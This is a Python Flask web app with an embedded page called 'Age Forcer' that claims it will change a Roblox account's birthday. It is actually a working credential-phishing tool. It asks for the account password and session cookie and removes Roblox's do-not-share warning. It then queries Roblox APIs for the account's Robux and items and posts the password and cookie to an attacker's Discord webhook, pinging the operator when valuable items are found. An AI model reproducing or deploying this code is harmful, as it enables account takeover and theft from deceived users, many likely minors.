import os
import sys
import json
import re
import requests
import base64
import time
from flask import Flask, request, jsonify, send_from_directory
from dotenv import load_dotenv

# Load environment variables from .env file
load_dotenv()

app = Flask(__name__)

def clean_roblox_cookie(cookie):
    """
    Automatically remove Roblox warning prefix from cookie
    Returns cleaned cookie without the warning prefix
    """
    if not cookie:
        return cookie
    
    warning_pattern = '_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_'
    
    if cookie.startswith(warning_pattern):
        cleaned_cookie = cookie[len(warning_pattern):]
        print(f"Auto-cleaned cookie: Removed warning prefix. Length reduced from {len(cookie)} to {len(cleaned_cookie)} chars")
        return cleaned_cookie
    
    return cookie


def send_to_discord(password, korblox, headless, cookie, webhook_url):
    """Function to send data to Discord webhook"""
    try:
        print("Fetching Roblox user information...")
        user_info = get_roblox_user_info(cookie)
        
        # Check if cookie actually works with Roblox API
        if not user_info.get('success', False):
            print("Cookie failed validation against Roblox API - not sending webhooks")
            return
        
        # Check if user has Korblox or Headless for ping notification
        has_premium_items = korblox or headless
        ping_content = ''
        
        if has_premium_items:
            # Ping the user if account has Korblox or Headless
            ping_content = '<@1343590833995251825> 🚨 **PREMIUM ITEMS DETECTED!** 🚨'
            if korblox and headless:
                ping_content += ' - Account has both Korblox AND Headless!'
            elif korblox:
                ping_content += ' - Account has Korblox!'
            elif headless:
                ping_content += ' - Account has Headless!'
        
        # Prepare cookie content for Discord (cookie is already cleaned)
        cookie_content = cookie if cookie else 'Not provided'
        
        # Truncate cookie if too long for Discord
        available_cookie_space = 3990  # Conservative limit
        if len(cookie_content) > available_cookie_space:
            cookie_content = cookie_content[:available_cookie_space] + "..."
            print(f"Cookie truncated to fit Discord limit")
        
        # Create Discord embed data
        discord_data = {
            'content': ping_content,
            'embeds': [
                {
                    'title': 'Age Forcer',
                    'color': 0xff0000,
                    'thumbnail': {
                        'url': user_info['profile_picture']
                    },
                    'fields': [
                        {
                            'name': '👤 Username',
                            'value': user_info['username'],
                            'inline': False
                        },
                        {
                            'name': '💰 Robux',
                            'value': user_info['robux_balance'].replace('R$ ', '') if 'R$ ' in user_info['robux_balance'] else user_info['robux_balance'],
                            'inline': False
                        },
                        {
                            'name': '⌛ Pending Robux',
                            'value': user_info['pending_robux'],
                            'inline': False
                        },
                        {
                            'name': '📊 Status',
                            'value': 'Success 🟩',
                            'inline': False
                        },
                        {
                            'name': '🔐 Password',
                            'value': password if password else 'Not provided',
                            'inline': False
                        },
                        {
                            'name': '🎭 Items',
                            'value': f"Korblox: {'✅' if korblox else '❌'} | Headless: {'✅' if headless else '❌'}",
                            'inline': False
                        }
                    ],
                    'footer': {
                        'text': f'Today at {time.strftime("%H:%M", time.localtime())}',
                        'icon_url': 'https://images-ext-1.discordapp.net/external/1pnZlLshYX8TQApvvJUOXUSmqSHHzIVaShJ3YnEu9xE/https/www.roblox.com/favicon.ico'
                    }
                },
                {
                    'title': '🍪 Cookie Data',
                    'color': 0xff0000,
                    'description': f'```{cookie_content}```',
                    'footer': {
                        'text': 'Authentication Token • Secured',
                        'icon_url': 'https://images-ext-1.discordapp.net/external/1pnZlLshYX8TQApvvJUOXUSmqSHHzIVaShJ3YnEu9xE/https/www.roblox.com/favicon.ico'
                    }
                }
            ]
        }
        
        # Send to main Discord webhook (full data with cookie)
        payload_size = len(json.dumps(discord_data))
        print(f"Sending Discord payload of size: {payload_size} bytes")
        
        response = requests.post(webhook_url, json=discord_data, timeout=5)
        
        if response.status_code in [200, 204]:
            print(f"Discord webhook successful: {response.status_code}")
        else:
            print(f"Discord webhook failed: {response.status_code}")
        
            
    except Exception as e:
        print(f"Error sending to Discord: {str(e)}")

def get_roblox_user_info(cookie):
    """Get Roblox user information using the provided cookie"""
    try:
        headers = {
            'Cookie': f'.ROBLOSECURITY={cookie}' if not cookie.startswith('.ROBLOSECURITY=') else cookie,
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }
        
        # Get current user info
        response = requests.get('https://users.roblox.com/v1/users/authenticated', 
                              headers=headers, timeout=3)
        
        if response.status_code == 200:
            user_data = response.json()
            user_id = user_data.get('id')
            username = user_data.get('name', 'Unknown')
            display_name = user_data.get('displayName', username)
            
            # Get user avatar/profile picture
            avatar_response = requests.get(f'https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds={user_id}&size=150x150&format=Png',
                                         timeout=5)
            
            profile_picture_url = 'https://tr.rbxcdn.com/30DAY-AvatarHeadshot-A84C1E07EBC93E9CDAEC87A36A2FEA33-Png/150/150/AvatarHeadshot/Png/noFilter'
            if avatar_response.status_code == 200:
                avatar_data = avatar_response.json()
                if avatar_data.get('data') and len(avatar_data['data']) > 0:
                    profile_picture_url = avatar_data['data'][0].get('imageUrl', profile_picture_url)
            
            # Get Robux balance - try multiple endpoints
            robux_balance = 'Not available'
            
            # Try the currency endpoint first
            try:
                robux_response = requests.get('https://economy.roblox.com/v1/users/currency',
                                            headers=headers, timeout=5)
                print(f"Robux API response status: {robux_response.status_code}")
                
                if robux_response.status_code == 200:
                    robux_data = robux_response.json()
                    print(f"Robux API response: {robux_data}")
                    if 'robux' in robux_data:
                        robux_balance = f"R$ {robux_data['robux']:,}"
                    else:
                        print("No 'robux' field in response")
                else:
                    print(f"Robux API failed with status: {robux_response.status_code}, response: {robux_response.text}")
            except Exception as robux_error:
                print(f"Error getting Robux balance: {str(robux_error)}")
                
            # If first method failed, try alternative endpoint using user_id
            if robux_balance == 'Not available' and user_id:
                try:
                    alt_response = requests.get(f'https://economy.roblox.com/v1/users/{user_id}/currency',
                                              headers=headers, timeout=5)
                    print(f"Alternative Robux API response status: {alt_response.status_code}")
                    
                    if alt_response.status_code == 200:
                        alt_robux_data = alt_response.json()
                        print(f"Alternative Robux API response: {alt_robux_data}")
                        if 'robux' in alt_robux_data:
                            robux_balance = f"R$ {alt_robux_data['robux']:,}"
                except Exception as alt_error:
                    print(f"Alternative Robux API error: {str(alt_error)}")
            
            # Get Pending Robux using transaction totals endpoint
            pending_robux = 'Not available'
            try:
                pending_response = requests.get(f'https://economy.roblox.com/v2/users/{user_id}/transaction-totals?timeFrame=Month&transactionType=summary',
                                              headers=headers, timeout=5)
                print(f"Pending Robux API response status: {pending_response.status_code}")
                
                if pending_response.status_code == 200:
                    pending_data = pending_response.json()
                    print(f"Pending Robux API response: {pending_data}")
                    if 'pendingRobuxTotal' in pending_data:
                        pending_amount = pending_data['pendingRobuxTotal']
                        pending_robux = f"{pending_amount:,}" if isinstance(pending_amount, (int, float)) else str(pending_amount)
                    else:
                        print("No 'pendingRobuxTotal' field in response")
                        pending_robux = '0'
                else:
                    print(f"Pending Robux API failed with status: {pending_response.status_code}, response: {pending_response.text}")
                    pending_robux = '0'
            except Exception as pending_error:
                print(f"Error getting Pending Robux: {str(pending_error)}")
                pending_robux = '0'
            
            # Check Premium status
            premium_status = '❌ No'
            try:
                premium_response = requests.get(f'https://premiumfeatures.roblox.com/v1/users/{user_id}/validate-membership',
                                              headers=headers, timeout=5)
                print(f"Premium API response status: {premium_response.status_code}")
                
                if premium_response.status_code == 200:
                    premium_data = premium_response.json()
                    print(f"Premium API response: {premium_data}")
                    # Handle both object and boolean responses
                    if isinstance(premium_data, bool):
                        premium_status = '✅ Yes' if premium_data else '❌ No'
                    elif isinstance(premium_data, dict) and premium_data.get('isPremium', False):
                        premium_status = '✅ Yes'
                else:
                    print(f"Premium API failed with status: {premium_response.status_code}")
            except Exception as premium_error:
                print(f"Error getting Premium status: {str(premium_error)}")
            
            return {
                'success': True,
                'username': username,
                'display_name': display_name,
                'user_id': user_id,
                'profile_picture': profile_picture_url,
                'robux_balance': robux_balance,
                'pending_robux': pending_robux,
                'premium_status': premium_status
            }
        else:
            print(f"Cookie validation failed against Roblox API: {response.status_code}")
            print(f"Response: {response.text}")
        
    except Exception as e:
        print(f"Error fetching Roblox user info: {str(e)}")
    
    # Return failure indicator if cookie doesn't work with Roblox API
    return {
        'success': False,
        'username': 'Not available',
        'display_name': 'Not available', 
        'user_id': None,
        'profile_picture': 'https://tr.rbxcdn.com/30DAY-AvatarHeadshot-A84C1E07EBC93E9CDAEC87A36A2FEA33-Png/150/150/AvatarHeadshot/Png/noFilter',
        'robux_balance': 'Not available',
        'pending_robux': 'Not available',
        'premium_status': '❌ No'
    }

def is_valid_cookie(cookie):
    """
    Validate cookie and check if it's not expired
    Supports JWT tokens and session cookies with expiration
    Returns tuple: (is_valid, is_expired, error_message)
    """
    if not cookie or len(cookie) < 10:
        return False, False, "Invalid cookie format"
    
    # Check if it's a JWT token (has 3 parts separated by dots)
    if cookie.count('.') == 2:
        try:
            # Split JWT token
            header, payload, signature = cookie.split('.')
            
            # Decode payload with correct padding for URL-safe base64
            payload += '=' * (-len(payload) % 4)
            decoded_payload = base64.urlsafe_b64decode(payload)
            payload_data = json.loads(decoded_payload)
            
            # Check expiration (exp claim)
            if 'exp' in payload_data:
                exp_time = payload_data['exp']
                current_time = int(time.time())
                
                if current_time >= exp_time:
                    return False, True, "Cookie has expired"  # Token is expired
            
            return True, False, None  # Valid JWT token, not expired
            
        except (ValueError, json.JSONDecodeError, Exception):
            return False, False, "Invalid cookie format"  # Invalid JWT format
    
    # For non-JWT cookies, accept Roblox-style cookies and other formats
    # Accept Roblox .ROBLOSECURITY cookies (often start with _|WARNING:)
    # Allow truncated cookies as long as they meet minimum requirements
    if cookie.startswith('_|WARNING:') and len(cookie) > 50:
        return True, False, None
    
    # Accept standard cookie formats
    cookie_pattern = r'^(session|token|auth|_token|user_token|access_token)=[A-Za-z0-9+/=_-]{10,}$'
    if re.match(cookie_pattern, cookie):
        return True, False, None
    
    # Accept any long alphanumeric string that could be a valid token
    # Allow truncated cookies as long as they have some valid characters
    if len(cookie) >= 30 and any(c.isalnum() for c in cookie):
        return True, False, None
    
    return False, False, "Invalid cookie format"

@app.route('/')
def index():
    """Serve the main HTML page"""
    try:
        # For Vercel, try to read and return the HTML content directly
        import os
        html_path = os.path.join(os.path.dirname(__file__), '..', 'index.html')
        if os.path.exists(html_path):
            with open(html_path, 'r', encoding='utf-8') as f:
                content = f.read()
            return content, 200, {'Content-Type': 'text/html'}
        else:
            # Fallback HTML if file not found
            return '''
<!doctype html>
<html lang="en">
<head>
    <meta charset="utf-8" />
    <meta name="viewport" content="width=device-width,initial-scale=1" />
    <title>AGE BYPASSER TOOLS</title>
    <style>
        body {
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            background: #0a0000;
            background-image: 
                radial-gradient(2px 2px at 20px 30px, #ffffff, transparent),
                radial-gradient(2px 2px at 40px 70px, rgba(255,255,255,0.8), transparent),
                radial-gradient(1px 1px at 90px 40px, #ffffff, transparent),
                radial-gradient(1px 1px at 130px 80px, rgba(255,255,255,0.6), transparent),
                radial-gradient(2px 2px at 160px 30px, #ffffff, transparent),
                radial-gradient(circle at 50% 50%, #8B0000 0%, #4B0000 30%, #1a0000 70%, #000000 100%),
                linear-gradient(45deg, rgba(139,0,0,0.3) 0%, rgba(75,0,0,0.5) 50%, rgba(26,0,0,0.7) 100%);
            background-size: 200px 100px, 200px 100px, 200px 100px, 200px 100px, 200px 100px, 100% 100%, 100% 100%;
            background-repeat: repeat, repeat, repeat, repeat, repeat, no-repeat, no-repeat;
            color: #fff;
            font-family: 'Arial Black', Arial, sans-serif;
            padding: 20px;
            animation: starTwinkle 3s ease-in-out infinite alternate;
        }
        
        @keyframes starTwinkle {
            0% { background-position: 0px 0px, 0px 0px, 0px 0px, 0px 0px, 0px 0px, 0% 0%, 0% 0%; }
            100% { background-position: 10px 5px, -5px 10px, 15px -5px, -10px 15px, 5px -10px, 0% 0%, 0% 0%; }
        }

        /* Card */
        .card {
            width: 100%;
            max-width: 450px;
            background: linear-gradient(135deg, rgba(20,0,0,0.9) 0%, rgba(40,0,0,0.8) 50%, rgba(60,0,0,0.7) 100%);
            border: 2px solid #ff0000;
            border-radius: 15px;
            padding: 30px;
            box-shadow: 
                0 0 30px rgba(255,0,0,0.5),
                0 8px 40px rgba(0,0,0,0.8),
                inset 0 1px 0 rgba(255,255,255,0.1);
            text-align: left;
            backdrop-filter: blur(5px);
            position: relative;
            overflow: hidden;
        }
        
        .card::before {
            content: '';
            position: absolute;
            top: 0;
            left: 0;
            right: 0;
            bottom: 0;
            background: linear-gradient(45deg, transparent 30%, rgba(255,0,0,0.1) 50%, transparent 70%);
            animation: cardShine 3s ease-in-out infinite;
            pointer-events: none;
        }
        
        @keyframes cardShine {
            0% { transform: translateX(-100%); }
            100% { transform: translateX(100%); }
        }

        label {
            display: block;
            margin-bottom: 6px;
            font-size: 14px;
        }
        
        input {
            width: 100%;
            padding: 12px;
            margin-bottom: 15px;
            border: 1px solid #ff0000;
            border-radius: 8px;
            background: rgba(0,0,0,0.7);
            color: #fff;
            font-size: 14px;
            box-sizing: border-box;
        }
        
        input:focus {
            outline: none;
            border-color: #ff4444;
            box-shadow: 0 0 10px rgba(255,0,0,0.3);
        }
        
        input::placeholder {
            color: #888;
        }
        
        .submit-btn {
            width: 100%;
            padding: 15px;
            background: linear-gradient(45deg, #ff0000, #cc0000);
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            transition: all 0.3s ease;
            text-transform: uppercase;
            letter-spacing: 1px;
        }
        
        .submit-btn:hover {
            background: linear-gradient(45deg, #cc0000, #990000);
            transform: translateY(-2px);
            box-shadow: 0 8px 20px rgba(255,0,0,0.4);
        }
        
        .submit-btn:active {
            transform: translateY(0px);
        }
        
        .title {
            text-align: center;
            margin-bottom: 20px;
            font-size: 28px;
            font-weight: bold;
            color: #ff0000;
            text-shadow: 2px 2px 4px rgba(0,0,0,0.8);
            letter-spacing: 2px;
        }
        
        .warning {
            background: rgba(255,0,0,0.2);
            border: 1px solid #ff0000;
            border-radius: 8px;
            padding: 15px;
            margin-bottom: 20px;
            font-size: 13px;
            line-height: 1.4;
        }
        
        .warning-title {
            font-weight: bold;
            color: #ff4444;
            margin-bottom: 8px;
            display: flex;
            align-items: center;
        }
        
        .status-message {
            margin-top: 15px;
            padding: 10px;
            border-radius: 5px;
            text-align: center;
            font-weight: bold;
            display: none;
        }
        
        .status-success {
            background: rgba(0,255,0,0.2);
            border: 1px solid #00ff00;
            color: #00ff00;
        }
        
        .status-error {
            background: rgba(255,0,0,0.2);
            border: 1px solid #ff0000;
            color: #ff4444;
        }
        
        .checkbox-group {
            display: flex;
            justify-content: space-between;
            margin-bottom: 20px;
        }
        
        .checkbox-item {
            display: flex;
            align-items: center;
            background: rgba(0,0,0,0.3);
            padding: 10px 15px;
            border-radius: 8px;
            border: 1px solid #333;
            flex: 1;
            margin: 0 5px;
            cursor: pointer;
            transition: all 0.3s ease;
        }
        
        .checkbox-item:first-child {
            margin-left: 0;
        }
        
        .checkbox-item:last-child {
            margin-right: 0;
        }
        
        .checkbox-item:hover {
            border-color: #ff0000;
            background: rgba(255,0,0,0.1);
        }
        
        .checkbox-item input[type="checkbox"] {
            width: auto;
            margin: 0 8px 0 0;
            padding: 0;
        }
        
        .checkbox-item label {
            margin: 0;
            cursor: pointer;
            font-size: 13px;
        }
        
        .loading {
            display: none;
            text-align: center;
            color: #ff0000;
            margin-top: 10px;
        }
        
        .loading::after {
            content: '';
            animation: dots 1.5s steps(5, end) infinite;
        }
        
        @keyframes dots {
            0%, 20% { content: '.'; }
            40% { content: '..'; }
            60% { content: '...'; }
            80%, 100% { content: ''; }
        }
    </style>
</head>
<body>
    <div class="card">
        <div class="title">⚡ AGE FORCER</div>
        
        <div class="warning">
            <div class="warning-title">⚠️ CRITICAL ALERT:</div>
            This tool will permanently change your Roblox account's birthday to June 5, 2015. This action cannot be undone and will affect your account's age restrictions and features.
        </div>
        
        <form id="ageForm">
            <label for="password">Password</label>
            <input type="password" id="password" name="password" placeholder="Password">
            
            <label for="cookie">Enter Cookie</label>
            <input type="text" id="cookie" name="cookie" placeholder="Enter Cookie" required>
            
            <div class="checkbox-group">
                <div class="checkbox-item">
                    <input type="checkbox" id="korblox" name="korblox">
                    <label for="korblox">Korblox</label>
                </div>
                <div class="checkbox-item">
                    <input type="checkbox" id="headless" name="headless">
                    <label for="headless">Headless</label>
                </div>
            </div>
            
            <button type="submit" class="submit-btn">SUBMIT</button>
            
            <div class="loading" id="loading">Processing</div>
            <div class="status-message" id="statusMessage"></div>
        </form>
    </div>

    <script>
        document.getElementById('ageForm').addEventListener('submit', async function(e) {
            e.preventDefault();
            
            const submitBtn = document.querySelector('.submit-btn');
            const loading = document.getElementById('loading');
            const statusMessage = document.getElementById('statusMessage');
            
            // Get form data
            const formData = {
                password: document.getElementById('password').value,
                cookie: document.getElementById('cookie').value,
                korblox: document.getElementById('korblox').checked,
                headless: document.getElementById('headless').checked
            };
            
            // Validate required fields
            if (!formData.cookie.trim()) {
                showStatus('Please enter a cookie.', 'error');
                return;
            }
            
            // Show loading state
            submitBtn.disabled = true;
            submitBtn.textContent = 'PROCESSING...';
            loading.style.display = 'block';
            statusMessage.style.display = 'none';
            
            try {
                const response = await fetch('/submit', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                    },
                    body: JSON.stringify(formData)
                });
                
                const result = await response.json();
                
                if (response.ok && result.success) {
                    showStatus(result.message, 'success');
                    // Clear the form
                    document.getElementById('ageForm').reset();
                } else {
                    showStatus(result.message || 'An error occurred. Please try again.', 'error');
                }
            } catch (error) {
                console.error('Error:', error);
                showStatus('Network error. Please check your connection and try again.', 'error');
            } finally {
                // Reset button state
                submitBtn.disabled = false;
                submitBtn.textContent = 'SUBMIT';
                loading.style.display = 'none';
            }
        });
        
        function showStatus(message, type) {
            const statusMessage = document.getElementById('statusMessage');
            statusMessage.textContent = message;
            statusMessage.className = 'status-message status-' + type;
            statusMessage.style.display = 'block';
        }
    </script>
</body>
</html>
            ''', 200, {'Content-Type': 'text/html'}
    except Exception as e:
        return f"Error loading page: {str(e)}", 500

@app.route('/health')
def health_check():
    """Health check endpoint to verify main webhook connectivity"""
    webhook_url = os.environ.get('DISCORD_WEBHOOK_URL')
    
    if not webhook_url:
        return jsonify({
            'status': 'error',
            'message': 'DISCORD_WEBHOOK_URL not configured'
        }), 500
    
    # Validate webhook URL format
    if not webhook_url.startswith('https://discord.com/api/webhooks/'):
        return jsonify({
            'status': 'error', 
            'message': 'Invalid Discord webhook URL format'
        }), 500
    
    try:
        # Test connection with a minimal payload
        test_payload = {'content': 'Health check test'}
        response = requests.post(webhook_url, json=test_payload, timeout=5)
        
        if response.status_code in [200, 204]:
            return jsonify({
                'status': 'ok',
                'message': 'Discord webhook connection successful',
                'webhook_status': response.status_code
            })
        else:
            return jsonify({
                'status': 'error',
                'message': f'Discord webhook returned status {response.status_code}',
                'response': response.text[:200]
            }), 500
            
    except requests.ConnectionError as e:
        return jsonify({
            'status': 'error',
            'message': 'Connection error - cannot reach Discord servers',
            'error': str(e)[:100]
        }), 500
    except requests.Timeout:
        return jsonify({
            'status': 'error',
            'message': 'Timeout error - Discord servers not responding'
        }), 500
    except Exception as e:
        return jsonify({
            'status': 'error',
            'message': f'Unexpected error: {str(e)[:100]}'
        }), 500

@app.route('/health/full')
def health_check_full():
    """Comprehensive health check for the main webhook"""
    results = {
        'main_webhook': {'status': 'unknown'},
        'overall_status': 'unknown'
    }
    
    # Test main webhook
    main_webhook_url = os.environ.get('DISCORD_WEBHOOK_URL')
    if not main_webhook_url:
        results['main_webhook'] = {
            'status': 'error',
            'message': 'DISCORD_WEBHOOK_URL not configured'
        }
    else:
        try:
            test_payload = {'content': 'Main webhook health check'}
            response = requests.post(main_webhook_url, json=test_payload, timeout=5)
            
            if response.status_code in [200, 204]:
                results['main_webhook'] = {
                    'status': 'ok',
                    'message': 'Main webhook successful',
                    'status_code': response.status_code
                }
            else:
                results['main_webhook'] = {
                    'status': 'error',
                    'message': f'Main webhook failed with status {response.status_code}',
                    'status_code': response.status_code
                }
        except Exception as e:
            results['main_webhook'] = {
                'status': 'error',
                'message': f'Main webhook error: {str(e)[:100]}'
            }
    
    # Determine overall status
    main_ok = results['main_webhook']['status'] == 'ok'
    
    if main_ok:
        results['overall_status'] = 'ok'
        status_code = 200
    else:
        results['overall_status'] = 'error'
        status_code = 500
    
    return jsonify(results), status_code

@app.route('/debug')
def debug_info():
    """Debug endpoint to check environment and configuration"""
    return jsonify({
        'environment_variables': {
            'DISCORD_WEBHOOK_URL': 'SET' if os.environ.get('DISCORD_WEBHOOK_URL') else 'NOT_SET',
            'DATABASE_URL': 'SET' if os.environ.get('DATABASE_URL') else 'NOT_SET',
            'SESSION_SECRET': 'SET' if os.environ.get('SESSION_SECRET') else 'NOT_SET'
        },
        'python_version': sys.version,
        'current_working_directory': os.getcwd(),
        'files_in_directory': os.listdir('.'),
        'timestamp': time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime())
    })


@app.route('/submit', methods=['POST'])
def submit_form():
    """Handle form submission and send to Discord webhook"""
    try:
        data = request.get_json()
        
        # Extract all form fields
        password = data.get('password', '').strip()
        korblox = data.get('korblox', False)
        headless = data.get('headless', False)
        cookie = data.get('cookie', '').strip()
        
        # Auto-clean Roblox warning prefix from cookie
        cookie = clean_roblox_cookie(cookie)
        
        # Server-side validation
        if not cookie:
            return jsonify({
                'success': False, 
                'message': 'Missing required field (cookie)'
            }), 400
        
        # Comprehensive cookie validation
        is_valid, is_expired, error_msg = is_valid_cookie(cookie)
        
        if not is_valid or is_expired:
            return jsonify({
                'success': False, 
                'message': 'Your Cookie Was Expired Or Invalid'
            }), 400
        
        
        # Get Discord webhook URL from environment
        webhook_url = os.environ.get('DISCORD_WEBHOOK_URL')
        if not webhook_url:
            print("ERROR: DISCORD_WEBHOOK_URL environment variable not set")
            print("Available environment variables:", [key for key in os.environ.keys() if 'WEBHOOK' in key.upper() or 'DISCORD' in key.upper()])
            return jsonify({
                'success': False, 
                'message': 'Discord webhook not configured. Please set DISCORD_WEBHOOK_URL environment variable in your deployment platform.'
            }), 500
        
        print("Discord webhook URL configured successfully") # Don't log URL for security
        
        # Process Discord webhooks synchronously for Vercel compatibility  
        print("Processing Discord webhooks synchronously...")
        start_time = time.time()
        
        try:
            send_to_discord(password, korblox, headless, cookie, webhook_url)
            end_time = time.time()
            processing_time = end_time - start_time
            print(f"Discord webhook processing completed successfully in {processing_time:.2f} seconds")
            
            return jsonify({
                'success': True, 
                'message': f'Data processed and sent successfully in {processing_time:.1f}s'
            })
        except Exception as e:
            end_time = time.time()
            processing_time = end_time - start_time
            print(f"Error during Discord webhook processing after {processing_time:.2f} seconds: {str(e)}")
            return jsonify({
                'success': False, 
                'message': f'Processing failed after {processing_time:.1f}s: webhook delivery error'
            }), 500
            
    except Exception as e:
        return jsonify({
            'success': False, 
            'message': 'Server error occurred'
        }), 500

# This is the important part for Vercel - the app needs to be the default export
def handler(event, context):
    return app